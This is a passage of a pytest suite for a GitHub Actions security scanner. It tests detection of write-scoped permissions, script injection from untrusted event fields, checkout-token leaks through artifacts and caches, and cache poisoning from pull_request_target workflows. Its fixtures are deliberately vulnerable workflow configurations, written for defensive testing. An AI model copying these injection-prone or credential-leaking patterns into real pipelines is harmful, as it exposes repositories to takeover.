"""PW-08/PW-09: permission scopes and injection vectors across all scopes."""
import pytest

import pipewatch


def _docs(workflow, path="wf.yml"):
    return {path: workflow}


def _perm_titles(findings):
    return [f["title"] for f in findings]


# ── PW-08 ────────────────────────────────────────────────────────────────────

def test_top_level_write_permissions_flagged():
    docs = _docs({
        "on": "push",
        "permissions": {"contents": "write", "id-token": "write"},
        "jobs": {"j": {"runs-on": "ubuntu-latest", "steps": [{"run": "echo"}]}},
    })
    findings = pipewatch._check_permissions(docs)
    high = [f for f in findings if f["severity"] == "HIGH"]
    assert len(high) == 1
    assert "contents" in high[0]["evidence"]
    assert "id-token" not in high[0]["evidence"]


def test_top_level_admin_permissions_flagged():
    docs = _docs({"on": "push", "permissions": {"contents": "admin"},
                  "jobs": {}})
    assert any(f["severity"] == "HIGH" for f in pipewatch._check_permissions(docs))


def test_top_level_read_permissions_clean():
    docs = _docs({"on": "push", "permissions": {"contents": "read"},
                  "jobs": {"j": {"runs-on": "ubuntu-latest", "steps": [{"run": "echo"}]}}})
    assert pipewatch._check_permissions(docs) == []


def test_job_override_to_write_flagged_even_when_top_read():
    docs = _docs({
        "on": "push",
        "permissions": {"contents": "read"},
        "jobs": {"j": {"permissions": {"contents": "write"}, "steps": []}},
    })
    findings = pipewatch._check_permissions(docs)
    assert any("write-scoped" in f["title"] for f in findings)


def test_missing_permissions_block_flagged():
    docs = _docs({"on": "push", "jobs": {}})
    findings = pipewatch._check_permissions(docs)
    assert any("No permissions block" in f["title"] for f in findings)


def test_write_all_flagged():
    docs = _docs({"on": "push", "permissions": "write-all", "jobs": {}})
    assert any(f["severity"] == "HIGH" for f in pipewatch._check_permissions(docs))


def test_id_token_write_alone_is_clean():
    # id-token: write is required for Trusted Publishing / OIDC and grants no
    # repository write access -- it must not be a permission-misconfig.
    docs = _docs({
        "on": "push",
        "permissions": {"contents": "read", "id-token": "write"},
        "jobs": {"j": {"runs-on": "ubuntu-latest", "steps": [{"run": "echo"}]}},
    })
    assert pipewatch._check_permissions(docs) == []


def test_id_token_write_at_job_level_is_clean():
    docs = _docs({
        "on": "push",
        "permissions": {"contents": "read"},
        "jobs": {"publish": {"permissions": {"contents": "read", "id-token": "write"},
                             "steps": []}},
    })
    assert pipewatch._check_permissions(docs) == []


def test_id_token_does_not_mask_contents_write():
    docs = _docs({
        "on": "push",
        "permissions": {"contents": "write", "id-token": "write"},
        "jobs": {},
    })
    high = [f for f in pipewatch._check_permissions(docs) if f["severity"] == "HIGH"]
    assert len(high) == 1
    assert "contents" in high[0]["evidence"]
    assert "id-token" not in high[0]["evidence"]


def test_job_override_with_contents_write_still_flagged():
    docs = _docs({
        "on": "push",
        "permissions": {"contents": "read"},
        "jobs": {"publish": {
            "permissions": {"contents": "write", "id-token": "write"},
            "steps": [],
        }},
    })
    high = [f for f in pipewatch._check_permissions(docs) if f["severity"] == "HIGH"]
    assert len(high) == 1
    assert "contents" in high[0]["evidence"]
    assert "id-token" not in high[0]["evidence"]


def test_real_release_workflow_permissions_are_clean():
    from conftest import REPO_ROOT
    path = REPO_ROOT / ".github" / "workflows" / "release.yml"
    if not path.exists():
        pytest.skip("release workflow not present")
    doc = pipewatch._load_yaml(path.read_text())
    assert isinstance(doc, dict)
    assert pipewatch._check_permissions({"release.yml": doc}) == []


# ── PW-09 ────────────────────────────────────────────────────────────────────

def test_job_level_env_injection_detected():
    docs = _docs({
        "on": "pull_request",
        "jobs": {"j": {
            "runs-on": "ubuntu-latest",
            "env": {"TITLE": "${{ github.event.pull_request.title }}"},
            "steps": [{"run": 'echo "$TITLE"'}],
        }},
    })
    findings = pipewatch._check_script_injection(docs)
    assert len(findings) == 1
    assert "env:" in findings[0]["description"]
    assert "github.event.pull_request.title" in findings[0]["evidence"]


def test_workflow_level_env_injection_detected():
    docs = _docs({
        "on": "pull_request",
        "env": {"BODY": "${{ github.event.issue.body }}"},
        "jobs": {"j": {"steps": [{"run": 'printf "%s" "$BODY"'}]}},
    })
    assert len(pipewatch._check_script_injection(docs)) == 1


def test_step_env_injection_still_detected():
    docs = _docs({
        "on": "pull_request",
        "jobs": {"j": {"steps": [
            {"run": "echo hi", "env": {"T": "${{ github.event.pull_request.title }}"}}
        ]}},
    })
    assert len(pipewatch._check_script_injection(docs)) == 1


def test_job_env_flagged_even_if_run_does_not_expand_it():
    docs = _docs({
        "on": "pull_request",
        "jobs": {"j": {
            "env": {"TITLE": "${{ github.event.pull_request.title }}"},
            "steps": [{"run": "echo no expansion here"}],
        }},
    })
    findings = pipewatch._check_script_injection(docs)
    assert len(findings) == 1
    assert "job-level env" in findings[0]["title"]


def test_transitive_env_taint_is_propagated():
    docs = _docs({
        "on": "pull_request",
        "jobs": {"j": {
            "env": {"A": "${{ github.event.pull_request.title }}", "B": "${{ env.A }}"},
            "steps": [{"run": "echo $B"}],
        }},
    })
    findings = pipewatch._check_script_injection(docs)
    assert len(findings) == 1
    assert "B" in findings[0]["evidence"]


def test_direct_run_interpolation_detected():
    docs = _docs({
        "on": "pull_request",
        "jobs": {"j": {"steps": [{"run": 'echo "${{ github.event.pull_request.body }}"'}]}},
    })
    findings = pipewatch._check_script_injection(docs)
    assert len(findings) == 1
    assert "run:" in findings[0]["description"]


def test_newly_covered_dangerous_contexts():
    for expr in (
        "${{ github.event.workflow_run.head_branch }}",
        "${{ github.event.workflow_run.head_commit.message }}",
        "${{ github.event.head_commit.message }}",
        "${{ github.event.commits[0].message }}",
        "${{ github.event.commits[3].author.name }}",
        "${{ github.event.inputs.release_name }}",
        "${{ inputs.version }}",
    ):
        docs = _docs({"on": "push", "jobs": {"j": {"steps": [{"run": f"echo {expr}"}]}}})
        findings = pipewatch._check_script_injection(docs)
        assert findings, expr


def test_safe_contexts_not_flagged():
    for expr in (
        "${{ github.event.pull_request.number }}",
        "${{ github.sha }}",
        "${{ github.ref }}",
        "${{ secrets.MY_TOKEN }}",
    ):
        docs = _docs({"on": "push", "jobs": {"j": {"steps": [{"run": f"echo {expr}"}]}}})
        assert pipewatch._check_script_injection(docs) == [], expr


def test_pull_request_target_is_unsafe_chain_source():
    docs = {
        "source.yml": {"name": "src", "on": "pull_request_target",
                       "jobs": {}},
        "sink.yml": {"name": "sink",
                     "on": {"workflow_run": {"workflows": ["src"]}},
                     "permissions": {"contents": "write"},
                     "jobs": {}},
    }
    findings = pipewatch._check_workflow_run_chains(docs)
    assert len(findings) == 1
    assert findings[0]["category"] == "workflow-chain"
    assert "pull_request_target" in findings[0]["evidence"]


def test_workflow_run_workflows_string_shape():
    docs = {
        "source.yml": {"name": "src", "on": "pull_request", "jobs": {}},
        "sink.yml": {"name": "sink",
                     "on": {"workflow_run": {"workflows": "src"}},
                     "permissions": {"contents": "write"},
                     "jobs": {}},
    }
    assert len(pipewatch._check_workflow_run_chains(docs)) == 1


# ── PW-I1: checkout credentials vs artifact upload / cache save ─────────────

CHECKOUT = {"uses": "actions/checkout@v4"}
# Uploading the workspace is only a credential leak when hidden files are
# included -- .git is hidden and upload-artifact excludes it by default.
UPLOAD = {"uses": "actions/upload-artifact@v4",
          "with": {"name": "dist", "path": ".",
                   "include-hidden-files": True}}
CACHE = {"uses": "actions/cache@v4", "with": {"path": ".", "key": "k"}}


def _artifact_docs(steps, path="wf.yml"):
    return {path: {"on": "push", "jobs": {"build": {
        "runs-on": "ubuntu-latest", "steps": steps}}}}


def _artifact_findings(steps):
    return pipewatch._check_artifact_credential_leaks(_artifact_docs(steps))


def test_checkout_then_upload_flags():
    findings = _artifact_findings([CHECKOUT, UPLOAD])
    assert len(findings) == 1
    f = findings[0]
    assert f["severity"] == "HIGH"
    assert f["category"] == "artifact-integrity"
    assert f["id"].startswith("PW-ART-")
    assert "build" in f["title"]
    assert "upload" in f["title"].lower()
    assert "build" in f["description"]
    assert "v4" in f["description"]  # version-qualified
    assert "step[1]" in f["location"]
    assert "step[0]" in f["evidence"]


def test_native_fields_are_populated():
    f = _artifact_findings([CHECKOUT, UPLOAD])[0]
    assert f["workflow"] == "wf.yml"
    assert f["step"] == "build::step[1]"


def test_checkout_then_cache_save_flags():
    for step in (CACHE, {"uses": "actions/cache/save@v4",
                         "with": {"path": ".", "key": "k"}}):
        findings = _artifact_findings([CHECKOUT, step])
        assert len(findings) == 1, step
        assert "cache save" in findings[0]["title"], step


def test_cache_restore_and_lookup_only_are_safe():
    for step in (
        {"uses": "actions/cache/restore@v4", "with": {"path": ".", "key": "k"}},
        {"uses": "actions/cache@v4",
         "with": {"path": ".", "key": "k", "lookup-only": True}},
    ):
        assert _artifact_findings([CHECKOUT, step]) == [], step


def test_lookup_only_yes_still_saves():
    # YAML 1.1 `yes` stays the string "yes"; Actions compares it to "true",
    # so the cache is saved after all.
    doc = pipewatch._load_yaml("""\
on: push
jobs:
  build:
    steps:
      - uses: actions/checkout@v4
      - uses: actions/cache@v4
        with: {path: ., key: k, lookup-only: yes}
""")
    findings = pipewatch._check_artifact_credential_leaks({"wf.yml": doc})
    assert len(findings) == 1


def test_yaml11_bool_spellings_stay_strings():
    doc = pipewatch._load_yaml("a: yes\nb: true\nc: on\nd: false\n")
    assert doc == {"a": "yes", "b": True, "c": "on", "d": False}


def test_persist_credentials_false_is_safe():
    steps = [{"uses": "actions/checkout@v4",
              "with": {"persist-credentials": False}}, UPLOAD]
    assert _artifact_findings(steps) == []


def test_persist_credentials_string_false_is_safe():
    steps = [{"uses": "actions/checkout@v4",
              "with": {"persist-credentials": "false"}}, UPLOAD]
    assert _artifact_findings(steps) == []


def test_no_upload_or_cache_save_is_safe():
    assert _artifact_findings([CHECKOUT, {"run": "make test"}]) == []


def test_upload_before_checkout_is_safe():
    assert _artifact_findings([UPLOAD, CHECKOUT]) == []


def test_checkout_and_upload_in_different_jobs_are_safe():
    docs = {"wf.yml": {"on": "push", "jobs": {
        "build": {"runs-on": "ubuntu-latest", "steps": [CHECKOUT]},
        "publish": {"runs-on": "ubuntu-latest", "steps": [UPLOAD]},
    }}}
    assert pipewatch._check_artifact_credential_leaks(docs) == []


def test_unresolved_persist_credentials_is_flagged():
    steps = [{"uses": "actions/checkout@v4",
              "with": {"persist-credentials": "${{ inputs.persist }}"}}, UPLOAD]
    findings = _artifact_findings(steps)
    assert len(findings) == 1
    assert "unresolved" in findings[0]["evidence"]


def test_v6_checkout_is_not_a_workspace_leak():
    # v6 stores the token in $RUNNER_TEMP, not the workspace git config.
    assert _artifact_findings([{"uses": "actions/checkout@v6"}, UPLOAD]) == []
    assert _artifact_findings(
        [{"uses": "actions/checkout@v6.0.3"}, CACHE]) == []


def test_sha_checkout_is_flagged_conservatively():
    steps = [{"uses": "actions/checkout@df4cb1c069e1874edd31b4311f1884172cec0e10"},
             UPLOAD]
    findings = _artifact_findings(steps)
    assert len(findings) == 1
    assert "conservatively" in findings[0]["description"]
    assert "RUNNER_TEMP" in findings[0]["description"]


def test_upload_without_hidden_files_does_not_capture_git():
    steps = [CHECKOUT, {"uses": "actions/upload-artifact@v4",
                        "with": {"path": "."}}]
    assert _artifact_findings(steps) == []


def test_upload_of_git_dir_flags_without_hidden_files():
    steps = [CHECKOUT, {"uses": "actions/upload-artifact@v4",
                        "with": {"path": ".git"}}]
    assert len(_artifact_findings(steps)) == 1


def test_cache_path_outside_workspace_is_safe():
    steps = [CHECKOUT, {"uses": "actions/cache@v4",
                        "with": {"path": "~/.npm", "key": "k"}}]
    assert _artifact_findings(steps) == []


def test_upload_absolute_path_without_git_is_safe():
    steps = [CHECKOUT, {"uses": "actions/upload-artifact@v4",
                        "with": {"path": "/tmp/out"}}]
    assert _artifact_findings(steps) == []


def test_upload_absolute_git_path_flags():
    steps = [CHECKOUT, {"uses": "actions/upload-artifact@v4",
                        "with": {"path": "/home/runner/work/repo/repo/.git"}}]
    assert len(_artifact_findings(steps)) == 1


def test_multicheckout_same_path_safe_later_wins():
    # configureAuth() calls removeAuth(), so the second checkout clears the
    # first checkout's credentials at the same path.
    steps = [CHECKOUT,
             {"uses": "actions/checkout@v4",
              "with": {"persist-credentials": False}},
             CACHE]
    assert _artifact_findings(steps) == []


def test_multicheckout_different_path_keeps_earlier_auth():
    steps = [CHECKOUT,
             {"uses": "actions/checkout@v4",
              "with": {"path": "sub", "persist-credentials": False}},
             CACHE]
    findings = _artifact_findings(steps)
    assert len(findings) == 1
    assert "at '.'" in findings[0]["evidence"]


def test_checkout_action_regex_is_anchored():
    steps = [{"uses": "actions/checkout-something-else@v4"}, UPLOAD]
    assert _artifact_findings(steps) == []


def test_action_matching_is_case_insensitive():
    steps = [{"uses": "Actions/Checkout@v4"},
             {"uses": "Actions/Upload-Artifact@v4", "with": {"path": ".git"}}]
    assert len(_artifact_findings(steps)) == 1


def test_if_false_checkout_is_skipped():
    steps = [{"uses": "actions/checkout@v4", "if": "false"}, UPLOAD]
    assert _artifact_findings(steps) == []


def test_if_false_upload_is_skipped():
    steps = [CHECKOUT, {**UPLOAD, "if": "${{ false }}"}]
    assert _artifact_findings(steps) == []


# ── round-2 re-review: workspace suffixes, unknown paths, upload versions ────

def test_workspace_expression_suffix_matches_checkout_path():
    steps = [{"uses": "actions/checkout@v4", "with": {"path": "sub"}},
             {"uses": "actions/cache@v4",
              "with": {"path": "${{ github.workspace }}/sub", "key": "k"}}]
    assert len(_artifact_findings(steps)) == 1


def test_workspace_expression_git_path_upload():
    steps = [CHECKOUT, {"uses": "actions/upload-artifact@v4",
                        "with": {"path": "${{ github.workspace }}/.git"}}]
    assert len(_artifact_findings(steps)) == 1


def test_workspace_expression_root_cache():
    steps = [CHECKOUT, {"uses": "actions/cache@v4",
                        "with": {"path": "${{ github.workspace }}/", "key": "k"}}]
    assert len(_artifact_findings(steps)) == 1


def test_workspace_expression_checkout_path():
    steps = [{"uses": "actions/checkout@v4",
              "with": {"path": "${{ github.workspace }}/sub"}},
             {"uses": "actions/cache@v4", "with": {"path": "sub", "key": "k"}}]
    assert len(_artifact_findings(steps)) == 1


def test_unknown_checkout_path_matches_any_sink():
    steps = [{"uses": "actions/checkout@v4",
              "with": {"path": "${{ inputs.dir }}"}},
             {"uses": "actions/cache@v4",
              "with": {"path": "narrow", "key": "k"}}]
    assert len(_artifact_findings(steps)) == 1


def test_upload_v43_includes_hidden_files():
    steps = [CHECKOUT, {"uses": "actions/upload-artifact@v4.3.0",
                        "with": {"path": "."}}]
    assert len(_artifact_findings(steps)) == 1


def test_upload_v3_includes_hidden_files():
    steps = [CHECKOUT, {"uses": "actions/upload-artifact@v3",
                        "with": {"path": "."}}]
    assert len(_artifact_findings(steps)) == 1


def test_upload_v44_excludes_hidden_files_by_default():
    steps = [CHECKOUT, {"uses": "actions/upload-artifact@v4.4.0",
                        "with": {"path": "."}}]
    assert _artifact_findings(steps) == []


def test_upload_hidden_expression_is_conservative():
    steps = [CHECKOUT, {"uses": "actions/upload-artifact@v4",
                        "with": {"path": ".",
                                 "include-hidden-files": "${{ inputs.hidden }}"}}]
    assert len(_artifact_findings(steps)) == 1


def test_upload_sha_ref_hidden_is_conservative():
    steps = [CHECKOUT, {"uses": "actions/upload-artifact@0123456789abcdef",
                        "with": {"path": "."}}]
    assert len(_artifact_findings(steps)) == 1


def test_v6_runner_temp_cache_flags():
    steps = [{"uses": "actions/checkout@v6"},
             {"uses": "actions/cache@v4",
              "with": {"path": "${{ runner.temp }}", "key": "k"}}]
    findings = _artifact_findings(steps)
    assert len(findings) == 1
    assert "RUNNER_TEMP" in findings[0]["description"]


def test_v6_runner_temp_upload_flags():
    steps = [{"uses": "actions/checkout@v6"},
             {"uses": "actions/upload-artifact@v4",
              "with": {"path": "${{ runner.temp }}"}}]
    assert len(_artifact_findings(steps)) == 1


def test_v6_runner_temp_subdir_is_safe():
    steps = [{"uses": "actions/checkout@v6"},
             {"uses": "actions/cache@v4",
              "with": {"path": "${{ runner.temp }}/logs", "key": "k"}}]
    assert _artifact_findings(steps) == []


def test_v6_workspace_root_is_not_runner_temp():
    assert _artifact_findings([{"uses": "actions/checkout@v6"}, CACHE]) == []


def test_home_work_paths_are_flagged():
    for p in ("~/work", "~/work/myrepo"):
        steps = [CHECKOUT, {"uses": "actions/cache@v4",
                            "with": {"path": p, "key": "k"}}]
        assert len(_artifact_findings(steps)) == 1, p


def test_persist_credentials_no_disables_persistence():
    steps = [{"uses": "actions/checkout@v4",
              "with": {"persist-credentials": "no"}}, UPLOAD]
    assert _artifact_findings(steps) == []


def test_persist_credentials_yes_disables_persistence():
    # actions/checkout only enables persistence for the literal "true".
    steps = [{"uses": "actions/checkout@v4",
              "with": {"persist-credentials": "yes"}}, UPLOAD]
    assert _artifact_findings(steps) == []


# ── PW-I4: cache poisoning across workflows ──────────────────────────────────

KEY = "deps-${{ hashFiles('**/package-lock.json') }}-linux-x64"


def _cache_wf(on, steps, *, job="build", environment=None, permissions=None,
              name=None):
    job_def = {"runs-on": "ubuntu-latest", "steps": steps}
    if environment is not None:
        job_def["environment"] = environment
    doc = {"on": on, "jobs": {job: job_def}}
    if permissions is not None:
        doc["permissions"] = permissions
    if name is not None:
        doc["name"] = name
    return doc


def _poison_findings(docs):
    return pipewatch._check_cache_poisoning(docs)


def _save(key, uses="actions/cache/save@v4"):
    return {"uses": uses, "with": {"path": "~/.npm", "key": key}}


def _restore(key, restore_keys=None, uses="actions/cache/restore@v4"):
    with_block = {"path": "~/.npm", "key": key}
    if restore_keys is not None:
        with_block["restore-keys"] = restore_keys
    return {"uses": uses, "with": with_block}


def test_cache_poisoning_cross_workflow_flagged():
    docs = {
        "pr-target.yml": _cache_wf("pull_request_target", [_save(KEY)]),
        "release.yml": _cache_wf({"push": {"tags": ["v*"]}}, [_restore(KEY)],
                                 job="publish", name="release"),
    }
    findings = _poison_findings(docs)
    assert len(findings) == 1
    f = findings[0]
    assert f["severity"] == "HIGH"
    assert f["category"] == "artifact-integrity"
    assert f["id"] == "PW-CACHE-001"
    assert "pr-target.yml" in f["title"]
    assert "release.yml" in f["title"]
    assert "publish" in f["title"]
    assert "exact key" in f["evidence"]
    assert f["location"] == "release.yml::publish::step[0]"


def test_cache_poisoning_different_keys_safe():
    docs = {
        "pr-target.yml": _cache_wf("pull_request_target", [_save("deps-a")]),
        "release.yml": _cache_wf({"push": {"tags": ["v*"]}},
                                 [_restore("deps-b")], job="publish"),
    }
    assert _poison_findings(docs) == []


def test_cache_poisoning_both_trusted_workflows_safe():
    docs = {
        "main.yml": _cache_wf("push", [_save(KEY)]),
        "release.yml": _cache_wf({"push": {"tags": ["v*"]}}, [_restore(KEY)],
                                 job="publish"),
    }
    assert _poison_findings(docs) == []


def test_cache_poisoning_pull_request_writer_is_not_untrusted():
    # Forks cannot write the base branch's cache from a pull_request run.
    docs = {
        "pr.yml": _cache_wf("pull_request", [_save(KEY)]),
        "release.yml": _cache_wf({"push": {"tags": ["v*"]}}, [_restore(KEY)],
                                 job="publish"),
    }
    assert _poison_findings(docs) == []


def test_cache_poisoning_read_before_write_safe():
    steps = [_restore(KEY), _save(KEY)]
    docs = {"wf.yml": _cache_wf("pull_request_target", steps,
                               environment="production")}
    assert _poison_findings(docs) == []


def test_cache_poisoning_same_job_write_then_read_flagged():
    steps = [_save(KEY), _restore(KEY)]
    docs = {"wf.yml": _cache_wf("pull_request_target", steps,
                               environment="production")}
    findings = _poison_findings(docs)
    assert len(findings) == 1
    assert findings[0]["title"].count("wf.yml") == 2


def test_cache_poisoning_same_workflow_other_job_flagged():
    doc = {
        "on": "pull_request_target",
        "jobs": {
            "warm": {"runs-on": "ubuntu-latest", "steps": [_save(KEY)]},
            "publish": {"runs-on": "ubuntu-latest",
                        "environment": "production",
                        "steps": [_restore(KEY)]},
        },
    }
    findings = _poison_findings({"wf.yml": doc})
    assert len(findings) == 1
    assert "wf.yml::warm" in findings[0]["title"]
    assert "wf.yml::publish" in findings[0]["title"]


def test_cache_poisoning_prefix_overlap_flagged():
    # Only reader-prefix-of-writer restores: the requested key is looked up
    # exactly, then cached keys that start with it.
    for writer_key, reader_key in (
        ("deps-linux-x64", "deps-"),
        ("deps-${{ hashFiles('lock') }}", "deps-"),
        ("deps-${{ hashFiles('lock') }}-linux", "deps-${{ hashFiles('lock') }}"),
    ):
        docs = {
            "pr-target.yml": _cache_wf("pull_request_target", [_save(writer_key)]),
            "release.yml": _cache_wf({"push": {"tags": ["v*"]}},
                                     [_restore(reader_key)], job="publish"),
        }
        findings = _poison_findings(docs)
        assert len(findings) == 1, (writer_key, reader_key)
        assert "key prefix" in findings[0]["evidence"], (writer_key, reader_key)


def test_cache_poisoning_writer_shorter_prefix_not_flagged():
    # Restoring "deps-linux-x64" never reaches a cached "deps-" entry: the
    # prefix search goes reader -> writer, not writer -> reader.
    docs = {
        "pr-target.yml": _cache_wf("pull_request_target", [_save("deps-")]),
        "release.yml": _cache_wf({"push": {"tags": ["v*"]}},
                                 [_restore("deps-linux-x64")], job="publish"),
    }
    assert _poison_findings(docs) == []


def test_cache_poisoning_prefix_cut_inside_expression_rejected():
    # Without the guard this is a prefix match ("deps-${{ hash" starts
    # "deps-${{ hashFiles('a') }}"); the requested key is not a meaningful
    # prefix because it cuts an expression short.
    docs = {
        "pr-target.yml": _cache_wf("pull_request_target",
                                   [_save("deps-${{ hashFiles('a') }}")]),
        "release.yml": _cache_wf({"push": {"tags": ["v*"]}},
                                 [_restore("deps-${{ hash")], job="publish"),
    }
    assert _poison_findings(docs) == []
    assert pipewatch._cache_prefix_of(
        "deps-${{ hash", "deps-${{ hashFiles('a') }}") is False


def test_cache_poisoning_same_key_different_static_paths_safe():
    # The cache version is derived from the paths: same key, different paths
    # cannot restore each other.
    docs = {
        "pr-target.yml": _cache_wf("pull_request_target", [_save(KEY)]),
        "release.yml": _cache_wf({"push": {"tags": ["v*"]}}, [
            {"uses": "actions/cache/restore@v4",
             "with": {"path": "dist/", "key": KEY}}], job="publish"),
    }
    assert _poison_findings(docs) == []


def test_cache_poisoning_same_key_equivalent_paths_flagged():
    docs = {
        "pr-target.yml": _cache_wf("pull_request_target", [
            {"uses": "actions/cache/save@v4",
             "with": {"path": "${{ github.workspace }}/.npm", "key": KEY}}]),
        "release.yml": _cache_wf({"push": {"tags": ["v*"]}}, [
            {"uses": "actions/cache/restore@v4",
             "with": {"path": ".npm", "key": KEY}}], job="publish"),
    }
    assert len(_poison_findings(docs)) == 1


def test_cache_poisoning_unknown_path_stays_conservative():
    docs = {
        "pr-target.yml": _cache_wf("pull_request_target", [
            {"uses": "actions/cache/save@v4",
             "with": {"path": "${{ inputs.dir }}", "key": KEY}}]),
        "release.yml": _cache_wf({"push": {"tags": ["v*"]}}, [
            {"uses": "actions/cache/restore@v4",
             "with": {"path": "dist/", "key": KEY}}], job="publish"),
    }
    assert len(_poison_findings(docs)) == 1


def test_cache_poisoning_keys_are_case_sensitive():
    docs = {
        "pr-target.yml": _cache_wf("pull_request_target", [_save("Deps-Linux")]),
        "release.yml": _cache_wf({"push": {"tags": ["v*"]}},
                                 [_restore("deps-linux")], job="publish"),
    }
    assert _poison_findings(docs) == []


def test_cache_poisoning_restore_keys_cap():
    # 20 restore-keys are analyzed; the 21st (the only match) is dropped.
    keys = "\n".join([f"other-{i}" for i in range(20)] + ["deps-linux-"])
    docs = {
        "pr-target.yml": _cache_wf("pull_request_target",
                                   [_save("deps-linux-abc")]),
        "release.yml": _cache_wf({"push": {"tags": ["v*"]}},
                                 [_restore("no-match", restore_keys=keys)],
                                 job="publish"),
    }
    assert _poison_findings(docs) == []


def test_cache_poisoning_key_length_cap():
    # GitHub rejects keys over 512 chars. The boundary is written literally
    # (and the constant pinned) so raising the cap cannot silently pass.
    assert pipewatch._MAX_CACHE_KEY_CHARS == 512
    max_key = "a" * 512
    over_key = "a" * 513

    def docs(writer_key, reader_key):
        return {
            "pr-target.yml": _cache_wf("pull_request_target",
                                       [_save(writer_key)]),
            "release.yml": _cache_wf({"push": {"tags": ["v*"]}},
                                     [_restore(reader_key)], job="publish"),
        }

    assert len(_poison_findings(docs(max_key, max_key))) == 1
    assert _poison_findings(docs(over_key, max_key)) == []
    assert _poison_findings(docs(max_key, over_key)) == []


def test_cache_poisoning_findings_cap():
    writers = [_save(f"deps-{i:03d}") for i in range(101)]
    docs = {
        "pr-target.yml": _cache_wf("pull_request_target", writers),
        "release.yml": _cache_wf({"push": {"tags": ["v*"]}},
                                 [_restore("deps-")], job="publish"),
    }
    findings = _poison_findings(docs)
    assert len(findings) == 100
    assert "finding cap 100" in findings[-1]["evidence"]


def test_cache_poisoning_ops_cap_emits_coverage_gap():
    flood = [{"uses": "actions/cache/restore@v4",
              "with": {"path": "~/.npm", "key": f"flood-{i}"}}
             for i in range(pipewatch._MAX_CACHE_OPS)]
    docs = {
        "a-flood.yml": _cache_wf("pull_request_target", flood),
        "z-poison.yml": _cache_wf("pull_request_target", [_save(KEY)]),
        "z-release.yml": _cache_wf({"push": {"tags": ["v*"]}},
                                   [_restore(KEY)], job="publish"),
    }
    findings = _poison_findings(docs)
    assert [f["id"] for f in findings] == ["PW-CACHE-000"]
    assert findings[0]["category"] == "coverage-gap"
    assert findings[0]["non_scored"] is True
    assert "truncated" in findings[0]["title"].lower()


def test_cache_poisoning_cache_mode_read_at_workflow_level_suppresses():
    docs = {
        "pr-target.yml": {**_cache_wf("pull_request_target", [_save(KEY)]),
                          "cache-mode": "read"},
        "release.yml": _cache_wf({"push": {"tags": ["v*"]}}, [_restore(KEY)],
                                 job="publish"),
    }
    assert _poison_findings(docs) == []


def test_cache_poisoning_cache_mode_none_at_job_level_suppresses():
    docs = {
        "pr-target.yml": _cache_wf("pull_request_target", [_save(KEY)]),
        "release.yml": _cache_wf({"push": {"tags": ["v*"]}}, [_restore(KEY)],
                                 job="publish"),
    }
    docs["pr-target.yml"]["jobs"]["build"]["cache-mode"] = "none"
    assert _poison_findings(docs) == []


def test_cache_poisoning_job_cache_mode_overrides_workflow_read():
    docs = {
        "pr-target.yml": {**_cache_wf("pull_request_target", [_save(KEY)]),
                          "cache-mode": "read"},
        "release.yml": _cache_wf({"push": {"tags": ["v*"]}}, [_restore(KEY)],
                                 job="publish"),
    }
    docs["pr-target.yml"]["jobs"]["build"]["cache-mode"] = "write"
    findings = _poison_findings(docs)
    assert len(findings) == 1
    assert "cache-mode=write" in findings[0]["evidence"]


def test_cache_poisoning_cache_mode_write_only_flags():
    docs = {
        "pr-target.yml": {**_cache_wf("pull_request_target", [_save(KEY)]),
                          "cache-mode": "write-only"},
        "release.yml": _cache_wf({"push": {"tags": ["v*"]}}, [_restore(KEY)],
                                 job="publish"),
    }
    assert len(_poison_findings(docs)) == 1


def test_cache_poisoning_unresolved_cache_mode_is_conservative():
    docs = {
        "pr-target.yml": {**_cache_wf("pull_request_target", [_save(KEY)]),
                          "cache-mode": "${{ inputs.mode }}"},
        "release.yml": _cache_wf({"push": {"tags": ["v*"]}}, [_restore(KEY)],
                                 job="publish"),
    }
    assert len(_poison_findings(docs)) == 1


@pytest.mark.parametrize("trigger", [
    "pull_request_target", "workflow_run", "issue_comment", "issues",
    "discussion", "discussion_comment"])
def test_cache_poisoning_each_untrusted_trigger(trigger):
    docs = {
        "src.yml": _cache_wf(trigger, [_save(KEY)]),
        "release.yml": _cache_wf({"push": {"tags": ["v*"]}}, [_restore(KEY)],
                                 job="publish"),
    }
    assert len(_poison_findings(docs)) == 1, trigger


@pytest.mark.parametrize("trigger", [
    "push", "pull_request", "workflow_dispatch", "schedule", "release",
    "repository_dispatch"])
def test_cache_poisoning_trusted_triggers_are_not_writers(trigger):
    docs = {
        "src.yml": _cache_wf(trigger, [_save(KEY)]),
        "release.yml": _cache_wf({"push": {"tags": ["v*"]}}, [_restore(KEY)],
                                 job="publish"),
    }
    assert _poison_findings(docs) == [], trigger


def test_cache_poisoning_permission_privilege_flagged():
    docs = {
        "pr-target.yml": _cache_wf("pull_request_target", [_save(KEY)]),
        "ci.yml": _cache_wf("workflow_dispatch", [_restore(KEY)],
                            permissions={"contents": "write"}, name="ci"),
    }
    findings = _poison_findings(docs)
    assert len(findings) == 1
    assert "write permissions: contents" in findings[0]["evidence"]


def test_cache_poisoning_tag_push_privilege_flagged():
    docs = {
        "pr-target.yml": _cache_wf("pull_request_target", [_save(KEY)]),
        "ci.yml": _cache_wf({"push": {"tags": ["v*"]}}, [_restore(KEY)],
                            permissions={"contents": "read"}, name="ci"),
    }
    findings = _poison_findings(docs)
    assert len(findings) == 1
    assert "tag push trigger" in findings[0]["evidence"]


def test_cache_poisoning_release_trigger_privilege_flagged():
    docs = {
        "pr-target.yml": _cache_wf("pull_request_target", [_save(KEY)]),
        "ci.yml": _cache_wf("release", [_restore(KEY)],
                            permissions={"contents": "read"}, name="ci"),
    }
    findings = _poison_findings(docs)
    assert len(findings) == 1
    assert "release trigger" in findings[0]["evidence"]


def test_cache_poisoning_publish_job_name_privilege_flagged():
    docs = {
        "pr-target.yml": _cache_wf("pull_request_target", [_save(KEY)]),
        "ci.yml": _cache_wf("workflow_dispatch", [_restore(KEY)],
                            permissions={"contents": "read"}, job="publish",
                            name="ci"),
    }
    findings = _poison_findings(docs)
    assert len(findings) == 1
    assert "release/publish/deploy name: publish" in findings[0]["evidence"]


def test_cache_poisoning_restore_key_overlap_flagged():
    docs = {
        "pr-target.yml": _cache_wf("pull_request_target",
                                   [_save("deps-linux-abc123")]),
        "release.yml": _cache_wf(
            {"push": {"tags": ["v*"]}},
            [_restore("deps-other", restore_keys="deps-windows-\ndeps-linux-")],
            job="publish"),
    }
    findings = _poison_findings(docs)
    assert len(findings) == 1
    assert "restore-key" in findings[0]["evidence"]
    assert "deps-linux-" in findings[0]["evidence"]


def test_cache_poisoning_restore_key_list_shape():
    docs = {
        "pr-target.yml": _cache_wf("pull_request_target",
                                   [_save("deps-linux-abc123")]),
